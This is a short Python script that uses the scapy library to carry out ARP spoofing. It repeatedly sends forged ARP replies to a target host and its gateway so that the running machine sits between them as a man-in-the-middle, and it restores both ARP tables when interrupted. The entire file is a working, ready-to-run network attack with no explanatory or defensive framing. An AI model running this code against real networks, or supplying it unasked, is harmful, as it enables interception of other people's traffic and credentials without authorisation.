#!/usr/bin/env python3
from scapy.all import ARP, Ether, sendp, srp
import time, sys

def get_mac(ip):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip),
                 timeout=2, verbose=0)
    return ans[0][1].hwsrc if ans else None

def spoof(target_ip, spoof_ip, iface="eth0"):
    target_mac = get_mac(target_ip)
    pkt = Ether(dst=target_mac)/ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip
    )
    sendp(pkt, iface=iface, verbose=0)

def restore(target_ip, gateway_ip, iface="eth0"):
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)
    pkt = Ether(dst=target_mac)/ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=gateway_ip,
        hwsrc=gateway_mac
    )
    sendp(pkt, count=5, iface=iface, verbose=0)

if __name__ == "__main__":
    TARGET = sys.argv[1]
    GATEWAY = sys.argv[2]
    IFACE = sys.argv[3] if len(sys.argv) > 3 else "eth0"

    print(f"[*] ARP spoofing {TARGET} via {GATEWAY}")

    try:
        while True:
            spoof(TARGET, GATEWAY, IFACE)
            spoof(GATEWAY, TARGET, IFACE)
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables...")
        restore(TARGET, GATEWAY, IFACE)
        restore(GATEWAY, TARGET, IFACE)
